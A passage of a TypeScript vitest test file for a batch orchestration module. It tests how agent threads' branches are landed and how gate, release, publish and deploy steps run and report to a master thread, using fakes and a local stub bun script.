import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { BOARD_WATCH_MS, type BatchBoard, type BatchPushState, type BatchState } from '@shared/contract-batch'
import type { DeployStatus, HostLogPush } from '@shared/contract-host'
import type { AgentEvent, EventRow, SessionMeta } from '@shared/events'
import { Batches, RELEASE_NOTES_MAX, boundNotes, freshRow, handleBatch, releaseOutcome, releaseReach, releaseTag, spawnShellStep, type BatchesDeps, type PublishRun } from './batch'
import { BoardDigests, type BoardPush } from './boardDigest'
import { BoardWatch } from './boardWatch'
import { FocusSet } from './focus'
import { GateQueue, lineOf } from './gateQueue'
import { runGateStep, type GateRunOptions, type GateRunResult } from './gateRun'
import type { Landed } from './mergeReview'
import { MergeRefusal as MergeRefusalFor, ShuttingDown as ShuttingDownFor, branchOf as realBranchOf, fetchFastForward as realFetch, missingFrom as realMissing, revParse as realRevParse } from './mergeBranch'
import { execFileSync } from 'node:child_process'
import { MasterRules } from './masterRules'
import { patchStanding as applyPatch, type EffectiveRules, type StandingPatch } from '@shared/standingRules'

const meta = (id: string, patch: Partial<SessionMeta> = {}): SessionMeta =>
  ({ id, parentId: null, archived: false, createdAt: 1, status: 'idle', title: `T ${id}`, projectId: 'p1', threadType: 'implementation', ...patch }) as SessionMeta

/** Step specs by kind, the default names. */
const S = {
  land: { id: 'land', name: 'Land', kind: 'land' } as const,
  gate: { id: 'gate', name: 'Gate', kind: 'gate' } as const,
  release: { id: 'release', name: 'Release', kind: 'release' } as const,
  publish: { id: 'publish', name: 'Publish', kind: 'publish' } as const,
  deploy: { id: 'deploy', name: 'Deploy', kind: 'deploy' } as const
}
const FIVE = [S.land, S.gate, S.release, S.publish, S.deploy]

/** A fake deploy trigger: the files as a status, the log as pushes. */
function fakeDeploy() {
  let status: DeployStatus = { job: 'deploy', phase: 'idle', target: null, startedAt: null, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
  const subs = new Map<number, (push: HostLogPush) => void>()
  const requested: string[] = []
  let refuse: string | null = null
  const emit = (push: HostLogPush): void => {
    for (const s of subs.values()) s(push)
  }
  return {
    requested,
    refuse: (why: string | null) => (refuse = why),
    deploy: async (ref: string, id?: string) => {
      if (refuse) throw new Error(refuse)
      requested.push(ref)
      status = { ...status, phase: 'pending', target: ref, startedAt: 1, exit: null, ...(id ? { id } : {}) }
      return status
    },
    /** a push of any status (another deploy's, an older one's) */
    emit: (s: Partial<DeployStatus>) => {
      status = { ...status, ...s }
      emit({ push: 'host-log', job: 'deploy', status })
    },
    status: () => status,
    subscribe: (connection: number, send: (push: HostLogPush) => void) => {
      subs.set(connection, send)
      return () => void subs.delete(connection)
    },
    /** the runner writes a line */
    line: (text: string) => {
      status = { ...status, phase: 'running' }
      emit({ push: 'host-log', job: 'deploy', append: `${text}\n`, status })
    },
    /** the runner writes the exit file */
    exit: (code: number) => {
      status = { ...status, phase: 'done', finishedAt: 2, exit: code }
      emit({ push: 'host-log', job: 'deploy', status })
    },
    /** the files as a fresh process finds them */
    set: (s: Partial<DeployStatus>) => (status = { ...status, ...s })
  }
}

/** A fake Mac publish: lines fed by hand, the outcome resolved by hand. */
function fakePublish() {
  const calls: { sessionId: string; args: { sha: string; branch: string; version: string; notes: string } }[] = []
  let feed: ((line: string) => void) | null = null
  let settle: { resolve: (r: PublishRun) => void; reject: (e: Error) => void } | null = null
  let mac: string | (() => never) = 'env_mac'
  const stops: string[] = []
  return {
    calls,
    stops,
    noMac: () => {
      mac = () => {
        throw new Error('no Mac paired')
      }
    },
    line: (l: string) => feed?.(l),
    finish: (r: PublishRun) => settle?.resolve(r),
    fail: (why: string) => settle?.reject(new Error(why)),
    resolveMac: (_sessionId: string) => (typeof mac === 'string' ? mac : mac()),
    start: (sessionId: string, args: { sha: string; branch: string; version: string; notes: string }, onLine: (line: string) => void) => {
      calls.push({ sessionId, args })
      feed = onLine
      const done = new Promise<PublishRun>((resolve, reject) => (settle = { resolve, reject }))
      return { done, stop: async () => void stops.push(sessionId) }
    }
  }
}

/** A registry of a master `m` with children a, b (and a sub of a); a store of a map. */
function world(opts: { master?: string | null; branch?: string | null; children?: SessionMeta[] } = {}) {
  const sessions = new Map<string, SessionMeta>(
    (
      opts.children ?? [
        meta('m'),
        meta('b', { masterId: 'm', createdAt: 3, status: 'queued' }),
        meta('a', { masterId: 'm', createdAt: 2 }),
        meta('sub', { masterId: 'm', parentId: 'a', createdAt: 4 }),
        meta('other', { masterId: 'n' })
      ]
    ).map((s) => [s.id, s])
  )
  if (!sessions.has('m')) sessions.set('m', meta('m'))
  // The pin lives on the thread: 'm' unless the world names another master (or none).
  const pinned = opts.master === undefined ? 'm' : opts.master
  if (pinned && sessions.has(pinned)) sessions.set(pinned, { ...sessions.get(pinned)!, isMaster: true })
  const rows: Record<string, AgentEvent[]> = {}
  const batchCalls: { action: string; ids: string[]; cleanup?: boolean }[] = []
  const reports: { to: string; status: string; text: string }[] = []
  /** masters marked unread: a batch outcome is news */
  const marks: string[] = []
  const settings = new Map<string, string>()
  const metaListeners = new Set<(s: SessionMeta) => void>()
  const spoke = new Set<string>(['a', 'b', 'r'])
  /** when each thread last moved (lastActivityAt); unset reads as the world's start */
  const activity = new Map<string, number>()
  const registry: BatchesDeps['registry'] = {
    lastActivityAt: (id) => activity.get(id) ?? 1000,
    batchChildren: (masterId) =>
      [...sessions.values()].filter((s) => !s.archived && !s.parentId && s.masterId === masterId).sort((a, b) => a.createdAt - b.createdAt),
    get: (id) => sessions.get(id) ?? null,
    getProject: () => ({ id: 'p1', workspaceId: 'w1', name: 'p', mode: 'local', branch: 'master', cwd: '/repo', archived: false, createdAt: 1 }),
    append: (id, e) => void (rows[id] ??= []).push(e),
    hasCompletedTurn: (id) => spoke.has(id),
    setArchived: async (id, archived) => {
      const s = sessions.get(id)
      if (s) sessions.set(id, { ...s, archived })
    },
    deliverAgentReport: (to, r) => void reports.push({ to, status: r.status, text: r.text }),
    markUnread: (ids) => void marks.push(...ids),
    onMeta: (l) => {
      metaListeners.add(l)
      return () => metaListeners.delete(l)
    },
    onRemoved: () => () => {},
    setBatchMembership: (id, masterId) => {
      const s = sessions.get(id)!
      sessions.set(id, { ...s, masterId, startedBy: s.startedBy ?? masterId })
    },
    batch: async (action, ids, options) => {
      batchCalls.push({ action, ids: [...ids], ...(options?.cleanup !== undefined ? { cleanup: options.cleanup } : {}) })
      for (const id of ids) {
        const s = sessions.get(id)
        if (!s) continue
        sessions.set(id, action === 'archive' ? { ...s, archived: true } : { ...s, status: 'stopped' })
      }
      return { attempted: [...ids], succeeded: [...ids], failed: [] }
    }
  }
  const store = {
    getSetting: (k: string) => settings.get(k) ?? null,
    setSetting: (k: string, v: string | null) => void (v === null ? settings.delete(k) : settings.set(k, v)),
    settingsWithPrefix: (p: string) => new Map([...settings].filter(([k]) => k.startsWith(p)))
  }
  const runs: GateRunOptions[] = []
  let outcome: (o: GateRunOptions) => Partial<GateRunResult> = () => ({})
  const runGate = async (o: GateRunOptions): Promise<GateRunResult> => {
    runs.push(o)
    const own = outcome(o)
    const log =
      own.log ??
      (o.step === 'gate'
        ? 'gate: commit tier, 3 steps: typecheck, vitest, build\n› typecheck\n✓ typecheck 12s passed\n› vitest\n✓ vitest 40s passed\n› build\n✓ build 20s passed'
        : 'released v277 (tag release-277, package.json 1.0.277) — publish it with: bun run release:publish')
    for (const line of log.split('\n')) o.onLine?.(line)
    return { ok: true, log, ms: 72_000, exitCode: 0, ...own }
  }
  const merges: { cwd: string; branch: string; target: string; push: boolean }[] = []
  let refuseMerge: string | null = null
  const merge = async (cwd: string, branch: string, target: string, push: boolean) => {
    if (refuseMerge) throw new Error(refuseMerge)
    merges.push({ cwd, branch, target, push })
    return { sha: 'abcdef1234567890', merged: branch !== target, pushed: push }
  }
  const pushes: BatchState[] = []
  const deltas: BatchPushState[] = []
  const deploy = fakeDeploy()
  const publish = fakePublish()
  const announced: string[] = []
  let now = 1000
  const make = (extra: Partial<BatchesDeps> = {}) => {
    const b = new Batches({
      registry,
      store,
      runGate,
      queue: new GateQueue(),
      branchOf: async () => (opts.branch === undefined ? 'master' : opts.branch),
      revParse: async () => 'c0ffee0000000000000000000000000000000000',
      missingFrom: async () => [],
      merge,
      deploy,
      publish,
      announce: (v) => announced.push(v),
      now: () => now,
      pushEveryMs: 250,
      ...extra
    })
    b.onChange((s, p) => {
      pushes.push(s)
      deltas.push(p)
    })
    return b
  }
  const landed = (id: string, branch = `br-${id}`, subjects = [`${id}: did it`]): Landed => ({
    session: sessions.get(id)!,
    branch,
    target: 'master',
    sha: 'abc',
    subjects
  })
  const set = (id: string, patch: Partial<SessionMeta>): void => {
    const s = { ...sessions.get(id)!, ...patch }
    sessions.set(id, s)
    for (const l of metaListeners) l(s)
  }
  return {
    registry,
    store,
    sessions,
    rows,
    reports,
    marks,
    batchCalls,
    runs,
    merges,
    pushes,
    deltas,
    deploy,
    publish,
    announced,
    make,
    landed,
    set,
    activity,
    tick: (ms: number) => (now += ms),
    refuseMerge: (why: string | null) => (refuseMerge = why),
    setOutcome: (f: typeof outcome) => (outcome = f)
  }
}

const steps = (s: BatchState) => Object.fromEntries(s.steps.map((x) => [x.id, [x.status, x.detail]]))
const flush = () => new Promise((r) => setTimeout(r, 0))
/** Poll until `cond` holds, a few seconds at most. */
const until = async (cond: () => boolean, ms = 5000): Promise<void> => {
  const end = Date.now() + ms
  while (!cond()) {
    if (Date.now() > end) throw new Error('timed out')
    await new Promise((r) => setTimeout(r, 5))
  }
}
/** A real shell for the shell steps: /bin/sh, so the test never sources a login profile. */
const sh: BatchesDeps['shell'] = (run, cwd, onLine) => spawnShellStep(run, cwd, onLine, '/bin/sh')
/** A shell step spec; the cwd is a real directory (the world's /repo is not one) unless the test says otherwise. */
const shell = (id: string, run: string, extra: Partial<{ name: string; cwd: string | null; when: 'all-done' | 'each-landing' }> = {}) =>
  ({ id, name: extra.name ?? id[0].toUpperCase() + id.slice(1), kind: 'shell' as const, run, ...(extra.cwd === null ? {} : { cwd: extra.cwd ?? tmpdir() }), ...(extra.when ? { when: extra.when } : {}) })

describe('Batches: the rows and the rules', () => {
  it("an untouched batch is empty with the master's roots pending, oldest first", () => {
    const w = world()
    const b = w.make()
    const state = b.get('m')
    expect(state.rules).toEqual({ land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' })
    expect(state.steps.map((s) => [s.id, s.kind, s.status, s.log])).toEqual([
      ['land', 'land', 'pending', []],
      ['gate', 'gate', 'pending', []],
      ['release', 'release', 'pending', []]
    ])
    expect(state).toMatchObject({ landed: [], pending: ['a', 'b'], held: [], blocked: null, finishedAt: null })
    expect(w.pushes).toEqual([])
  })

  it('setRules merges a patch, validates it, pushes, and the tool answers the line; a non-master is refused', () => {
    const w = world()
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · Gate · Release · then notify.')
    const answer = b.rulesTool(master, { land: 'all-at-once', steps: [S.land, S.gate, S.release, { ...S.deploy, name: 'Deploy to the box' }], summary: 'Land all, gate, release, deploy' })
    expect(answer).toMatch(/^Rules set: land all at once · Gate · Release · Deploy to the box · then notify — "Land all, gate, release, deploy"\. The app runs the steps when every thread of the batch is done \(2 now\)/)
    expect(b.rules('m')).toMatchObject({ land: 'all-at-once', steps: [S.land, S.gate, S.release, { ...S.deploy, name: 'Deploy to the box' }] })
    expect(w.pushes.at(-1)?.rules.land).toBe('all-at-once')
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land', 'gate', 'release', 'deploy'])
    expect(b.rulesTool(master, { land: 'moon' as never })).toMatch(/^refused: land/)
    // The list's own rules: unique ids, one per built-in kind, run on shell steps alone, a land step added at the front.
    expect(b.rulesTool(master, { steps: [S.gate, { ...S.gate, id: 'gate2' }] })).toBe('refused: two gate steps; one per built-in kind')
    expect(b.rulesTool(master, { steps: [S.gate, { id: 'gate', name: 'Smoke', kind: 'shell', run: 'true' }] })).toBe('refused: step id "gate" is used twice')
    expect(b.rulesTool(master, { steps: [{ id: 'smoke', name: 'Smoke', kind: 'shell' }] })).toBe('refused: shell step "smoke" has no run')
    expect(b.rulesTool(master, { steps: [{ ...S.gate, run: 'x' }] })).toBe('refused: step "gate" is gate, which takes no run')
    expect(b.rulesTool(master, { steps: [{ id: 'bad id', name: 'x', kind: 'shell', run: 'true' }] })).toMatch(/^refused: step id "bad id"/)
    expect(b.rulesTool(master, { steps: [{ id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })).toMatch(/^Rules set: land all at once · Smoke · then notify/)
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land', 'smoke'])
    expect(b.rulesTool(w.sessions.get('a')!, { then: 'notify' })).toMatch(/^refused: batch_rules is for a master thread/)
    // A new instance reads them back.
    expect(w.make().rules('m').summary).toBe('Land all, gate, release, deploy')
  })

  it('batch_rules keeps the standing rules in words, says back what it set, and sets nothing when a field is refused', () => {
    const w = world()
    const rules = new MasterRules({
      getSession: (id) => w.sessions.get(id) ?? null,
      getSetting: (k) => w.store.getSetting(k),
      setSetting: (k, v) => w.store.setSetting(k, v),
      batchChildren: (id) => w.registry.batchChildren(id),
      hasUserText: () => true,
      live: () => [],
      whisper: () => {},
      whisperLive: async () => false
    })
    const patchStanding = (id: string, patch: StandingPatch): EffectiveRules => {
      const own = applyPatch(w.sessions.get(id)!.threadRules?.standing, patch, rules.inheritedBy(id))
      rules.change(id, () => w.sessions.set(id, { ...w.sessions.get(id)!, threadRules: own ? { standing: own } : null }))
      return rules.effectiveOf(id)
    }
    const b = w.make({ registry: { ...w.registry, masterRules: rules, patchStanding }, checkPick: (pick) => (pick.model === 'nope' ? 'no provider serves model "nope"' : null) })
    const master = (): SessionMeta => w.sessions.get('m')!
    // Read: the steps, then the standing rules as they stand (the defaults).
    expect(b.rulesTool(master())).toBe('Rules: land as they finish · Gate · Release · then notify. Standing rules: no model recipe · review Opus 9 and Sol 8, 2 rounds · touched tests · asks nothing.')
    // "Fable plans, Opus builds", "council to 9 and 8, two rounds", and a line of his own.
    const answer = b.rulesTool(master(), {
      standing: {
        recipe: { planner: { model: 'claude-fable-5-2', reasoning: 'high', context1m: true }, implementer: { model: 'claude-opus-5-5', reasoning: 'high', context1m: true } },
        review: { opus: 9, sol: 8, rounds: 2 },
        lines: ['Skip Muse in council.']
      }
    })
    expect(answer).toBe(
      'Standing rules set: planner Fable 5.2 High 1M, implementer Opus 5.5 High 1M · review Opus 9 and Sol 8, 2 rounds · touched tests · asks nothing · 1 line ("Skip Muse in council."). Every new thread of the batch reads them in its first message; the 2 already in it hear what changed at their next turn. app_start_thread fills a call that names no model from the recipe. Do not copy them into a brief. State them to the person.'
    )
    expect(master().threadRules?.standing).toEqual({
      recipe: { planner: { model: 'claude-fable-5-2', reasoning: 'high', context1m: true }, implementer: { model: 'claude-opus-5-5', reasoning: 'high', context1m: true } },
      review: { opus: 9, sol: 8, rounds: 2 },
      lines: ['Skip Muse in council.']
    })
    // The threads already in the batch owe the change.
    expect(rules.catchUp('a')).toContain('- Skip Muse in council.')
    // One part of the bar alone keeps the others; null puts a rule back.
    expect(b.rulesTool(master(), { standing: { review: { rounds: 3 }, lines: null } })).toMatch(/^Standing rules set: .* review Opus 9 and Sol 8, 3 rounds · touched tests · asks nothing\. Every/)
    // Steps and standing rules in one call.
    const both = b.rulesTool(master(), { then: 'archive-children', standing: { tests: 'suite', ask: 'interview' } })
    expect(both).toMatch(/^Rules set: .*then archive the children\. The app runs the steps .* Standing rules set: .*the whole suite · may ask\./)
    // A refused field sets nothing: not the steps, not the rules.
    expect(b.rulesTool(master(), { then: 'notify', standing: { recipe: { research: { model: 'nope' } } } })).toBe('refused: standing.recipe.research: no provider serves model "nope"')
    expect(b.rulesTool(master(), { then: 'notify', standing: { review: { opus: 12 } } })).toMatch(/^refused: standing\.review\.opus/)
    expect(b.rules('m').then).toBe('archive-children')
    expect(rules.effectiveOf('m').recipe.research).toBeUndefined()
    // A thread that is not a master sets none.
    expect(b.rulesTool(w.sessions.get('a')!, { standing: { tests: 'suite' } })).toMatch(/^refused: batch_rules is for a master thread/)
  })

  it('handleBatch: batch.get, batch.children, batch.setRules (partial) and batch.stopStep', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    const get = await handleBatch({ id: '1', method: 'batch.get', params: { masterId: 'm' } } as never, b, w.registry)
    expect(get.handled && (get.result as BatchState).landed).toEqual(['a'])
    const children = await handleBatch({ id: '2', method: 'batch.children', params: { masterId: 'm' } } as never, b, w.registry)
    expect(children.handled && (children.result as { children: SessionMeta[] }).children.map((s) => s.id)).toEqual(['a', 'b'])
    const set = await handleBatch({ id: '3', method: 'batch.setRules', params: { masterId: 'm', rules: { then: 'archive-children' } } } as never, b, w.registry)
    expect(set.handled && (set.result as BatchState).rules).toMatchObject({ then: 'archive-children', steps: [S.land, S.gate, S.release] })
    const stop = await handleBatch({ id: '4', method: 'batch.stopStep', params: { masterId: 'm', stepId: 'gate' } } as never, b, w.registry)
    expect(stop.handled && stop.result).toEqual({ stopped: false })
    expect(await handleBatch({ id: '5', method: 'session.list', params: {} } as never, b, w.registry)).toEqual({ handled: false })
  })

  it("a child's meta change reviews its batch through the registry's index by master alone", async () => {
    const w = world()
    const b = w.make()
    b.attach()
    const asked: string[] = []
    const own = w.registry.batchChildren
    w.registry.batchChildren = (masterId) => {
      asked.push(masterId)
      return own(masterId)
    }
    w.set('a', { status: 'running' })
    w.set('other', { status: 'running' })
    await Promise.resolve()
    await Promise.resolve()
    expect(asked.length).toBeGreaterThan(0)
    expect(new Set(asked)).toEqual(new Set(['m']))
  })

  it('a row from before the telemetry reads back: done is passed, a missing log is empty', () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', steps: [{ id: 'land', status: 'done', detail: '2 of 2 landed', at: 5 }, { id: 'gate', status: 'running', detail: '', at: 6 }], landed: ['a'] })
    )
    const state = w.make().get('m')
    expect(steps(state).land).toEqual(['passed', '2 of 2 landed'])
    expect(steps(state).gate).toEqual(['running', ''])
    expect(state.steps.every((s) => Array.isArray(s.log))).toBe(true)
    expect(state.steps.map((s) => s.id)).toEqual(['land', 'gate', 'release'])
  })

  it("a row from the fixed-five days reads its booleans as a steps list, keeping each step's telemetry", () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'all-at-once', gate: false, release: true, publish: true, deploy: 'box', then: 'archive-children' },
        steps: [{ id: 'land', status: 'passed', detail: '2 of 2 landed', at: 5, log: ['x landed'] }, { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 6, log: [] }],
        landed: ['a']
      })
    )
    const state = w.make().get('m')
    expect(state.rules).toEqual({ land: 'all-at-once', steps: [S.land, S.release, S.publish, S.deploy], then: 'archive-children' })
    expect(state.steps.map((s) => [s.id, s.status, s.detail])).toEqual([
      ['land', 'passed', '2 of 2 landed'],
      ['release', 'passed', 'release-9 tagged'],
      ['publish', 'pending', ''],
      ['deploy', 'pending', '']
    ])
  })

  it('a new steps list keeps the telemetry of a step whose id and kind stay, renames it, and drops the rest', () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    expect(steps(b.get('m')).land[0]).toBe('running')
    b.setRules('m', { steps: [{ ...S.gate, name: 'Check' }, { id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })
    const state = b.get('m')
    expect(state.steps.map((s) => [s.id, s.name, s.status])).toEqual([
      ['land', 'Land', 'running'],
      ['gate', 'Check', 'pending'],
      ['smoke', 'Smoke', 'pending']
    ])
    expect(state.steps[0].log).toEqual(['br-a landed'])
  })
})

describe('Batches: land', () => {
  it('as they finish: land runs from the first landing with a log line and progress, and the batch stays open', () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a', 'feat-a', ['a: one', 'a: two']))
    const state = b.get('m')
    expect(steps(state).land).toEqual(['running', '1 of 2 landed'])
    expect(state.steps[0].log).toEqual(['feat-a landed'])
    expect(state.steps[0].progress).toEqual({ done: 1, total: 2 })
    expect(state.steps[0].startedAt).toBe(1000)
    expect(state.landed).toEqual(['a'])
    expect(state.pending).toEqual(['b'])
    expect(b.open('m')).toBe(true)
    expect(w.pushes).toHaveLength(1)
  })

  it('all at once: merge_branch is held with the text, the branch recorded; as-they-finish holds nothing', () => {
    const w = world()
    const b = w.make()
    const a = w.sessions.get('a')!
    expect(b.hold(a, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })).toBeNull()
    b.setRules('m', { land: 'all-at-once' })
    const text = b.hold(a, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })
    expect(text).toBe('HELD: the batch lands all at once; the master will merge feat-a when every thread is done. Your work is recorded; you are done with it.')
    const state = b.get('m')
    expect(state.held).toEqual(['a'])
    expect(steps(state).land).toEqual(['running', '1 held for the end'])
    expect(state.steps[0].log).toEqual(['feat-a held for the end'])
    expect(b.hold(meta('x'), { cwd: '/repo', branch: 'x', target: 'master', push: false, subjects: [] })).toBeNull()
  })
})

describe('Batches: the end of the batch', () => {
  it('runs gate, release (pushed), rows the master and wakes it; then the batch is closed', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    // b still queued: nothing runs.
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    expect(w.runs.map((r) => [r.step, r.push ?? false, r.notes])).toEqual([
      ['gate', false, undefined],
      ['release', true, 'T m; a: one; b: two']
    ])
    const state = b.get('m')
    expect(steps(state)).toEqual({
      land: ['passed', '2 of 2 landed'],
      gate: ['passed', 'passed in 1m 12s'],
      release: ['passed', 'release-277 tagged']
    })
    expect(state.finishedAt).toBe(1000)
    expect(state.steps[1].log).toContain('✓ vitest 40s passed')
    expect(state.steps[1].progress).toEqual({ done: 3, total: 3 })
    expect(state.steps[1].startedAt).toBe(1000)
    expect(state.steps[1].endedAt).toBe(1000)
    expect(w.rows.m.filter((e) => e.type === 'notice').map((e) => (e as { kind: string }).kind + ': ' + (e as { message: string }).message)).toEqual([
      'gate: Gate passed on master',
      'gate: Release passed on master',
      'batch: Batch done: 2 of 2 landed, gate passed in 1m 12s, release-277 tagged in 0s'
    ])
    expect(w.reports).toEqual([
      { to: 'm', status: 'done', text: expect.stringContaining('<batch-report>\nThe batch is done: 2 of 2 landed, gate passed in 1m 12s, release-277 tagged in 0s.') }
    ])
    // The batch's outcome is news: the master reads unread.
    expect(w.marks).toEqual(['m'])
    expect(b.open('m')).toBe(false)
    // A second review runs nothing again.
    await b.review('m')
    expect(w.runs).toHaveLength(2)
  })

  it("the release step says what it takes to reach him: release.ts's line on the board and in the report, the box's version handed in", async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) =>
      o.step === 'release'
        ? {
            log: [
              'code-only update: offered to the linked Macs in 12 ms',
              'compared with v1.0.469, the version the feed serves',
              'release-277: needs a full release (Publish): scripts/app-mcp-bridge.mjs changed',
              'the box runs 1.0.1: Update it for the host half',
              'released v277 (tag release-277, package.json 1.0.277) — publish it with: bun run release:publish'
            ].join('\n')
          }
        : {}
    )
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    // The version deploy_watch reads (the fake trigger's) goes to release.ts, which says the box's line.
    expect(w.runs.find((r) => r.step === 'release')?.boxVersion).toBe('1.0.1')
    const said = 'release-277: needs a full release (Publish): scripts/app-mcp-bridge.mjs changed; the box runs 1.0.1: Update it for the host half'
    expect(steps(b.get('m')).release).toEqual(['passed', said])
    expect(w.reports).toEqual([{ to: 'm', status: 'done', text: expect.stringContaining(`gate passed in 1m 12s, ${said} in 0s.`) }])
  })

  it('a release step with no deploy trigger runs release.ts with no box version', async () => {
    const w = world()
    const b = w.make({ deploy: undefined })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    const release = w.runs.find((r) => r.step === 'release')
    expect(release).toBeDefined()
    expect(release?.boxVersion).toBeUndefined()
  })

  it('a release of 60 paragraph-long subjects: the spawn names a notes file, the file holds the bounded notes, and it is removed after', async () => {
    // A fake bun on the real spawn path (runGateStep finds BUN_INSTALL's
    // first): it records its argv and the notes file it was handed.
    const root = mkdtempSync(join(tmpdir(), 'tc-batch-notes-'))
    const tmp = join(root, 'tmp')
    mkdirSync(join(root, 'bin'))
    mkdirSync(tmp)
    const bun = join(root, 'bin', 'bun')
    writeFileSync(
      bun,
      `#!/bin/sh\nif [ "$1" = scripts/release.ts ]; then\n  printf '%s\\n' "$@" > "${root}/argv"\n  cp "$3" "${root}/notes"\n  echo 'released v277 (tag release-277, package.json 1.0.277)'\nelse\n  echo '✓ typecheck 1s'\nfi\n`
    )
    chmodSync(bun, 0o755)
    const env = { ...process.env, BUN_INSTALL: root, TMPDIR: tmp }
    const w = world()
    const subjects = Array.from({ length: 60 }, (_, i) => `Subject ${i} `.padEnd(3_000, 'x') + '\n\nbody that never ships')
    const b = w.make({ runGate: (o) => runGateStep({ ...o, cwd: root, env, stub: null }) })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a', 'feat-a', subjects.slice(0, 30)))
    b.landed(w.landed('b', 'feat-b', subjects.slice(30)))
    const saved = process.env.TMPDIR
    process.env.TMPDIR = tmp
    try {
      await b.review('m')
    } finally {
      if (saved === undefined) delete process.env.TMPDIR
      else process.env.TMPDIR = saved
    }
    expect(steps(b.get('m'))).toMatchObject({ gate: ['passed', expect.any(String)], release: ['passed', 'release-277 tagged'] })
    const argv = readFileSync(join(root, 'argv'), 'utf8').trim().split('\n')
    expect(argv[0]).toBe('scripts/release.ts')
    expect(argv[1]).toBe('--notes-file')
    expect(argv[3]).toBe('--push')
    expect(argv.every((a) => Buffer.byteLength(a) < 4096)).toBe(true)
    const notes = readFileSync(join(root, 'notes'), 'utf8')
    expect(Buffer.byteLength(notes)).toBeLessThanOrEqual(RELEASE_NOTES_MAX)
    expect(notes).toMatch(/^T m; Subject 0 x+; Subject 1 x+;/)
    expect(notes).not.toContain('body that never ships')
    expect(notes).toMatch(/; … and \d+ more$/)
    expect(existsSync(argv[2])).toBe(false)
    expect(readdirSync(tmp)).toEqual([])
    rmSync(root, { recursive: true, force: true })
  })

  it('a list of land alone: nothing run, the master still told', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 2 landed, 1 left out'] })
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    expect(w.reports[0].text).toContain('The batch is done: 1 of 2 landed, 1 left out.')
  })

  it('nothing landed (research only): the land step says so, and the steps after it still run on the project checkout', async () => {
    const w = world({ children: [meta('m'), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research' })] })
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(steps(b.get('m'))).toEqual({ land: ['passed', 'nothing landed'], gate: ['passed', 'passed in 1m 12s'], release: ['passed', 'release-277 tagged'] })
    expect(w.reports[0].text).toContain('The batch is done: nothing landed, gate passed in 1m 12s, release-277 tagged in 0s.')
  })

  it('steps nobody wrote are skipped when no thread can land and nothing landed; a landing the row keeps still gets them, its thread archived or not', async () => {
    const research = [meta('m'), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research' })]
    const w = world({ children: research })
    const b = w.make()
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toEqual({ land: ['passed', 'nothing landed'], gate: ['skipped', 'nothing landed'], release: ['skipped', 'nothing landed'] })
    expect(w.reports[0].text).toContain('The batch is done: nothing landed.')
    expect(b.open('m')).toBe(false)
    // An implementation thread landed and was archived while the research ran: the row keeps the landing, so the steps run.
    const w2 = world({ children: [...research.slice(0, 1), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research', status: 'running' }), meta('a', { masterId: 'm', createdAt: 3 })] })
    const b2 = w2.make()
    b2.landed(w2.landed('a', 'feat-a', ['a: one']))
    w2.set('a', { archived: true })
    w2.set('r', { status: 'idle' })
    await b2.review('m')
    expect(w2.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('children that landed on their own (never through merge_branch) still get the gate and the release; deploy without a release step before it is skipped as needing one', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.deploy] })
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(steps(b.get('m'))).toMatchObject({ land: ['passed', '0 of 2 landed, 2 left out'], gate: ['passed', 'passed in 1m 12s'], deploy: ['skipped', 'needs a release'] })
    expect(w.deploy.requested).toEqual([])
  })

  it('the land step counts only threads with a branch to land: planners never, a chat or research thread once it landed', async () => {
    const w = world({
      children: [
        meta('m'),
        meta('plan', { masterId: 'm', createdAt: 2, threadType: 'planning', status: 'done', planCompletedAt: 5, implementationId: 'a' }),
        meta('a', { masterId: 'm', createdAt: 3, planThreadId: 'plan' }),
        meta('impl', { masterId: 'm', createdAt: 4, status: 'done' }),
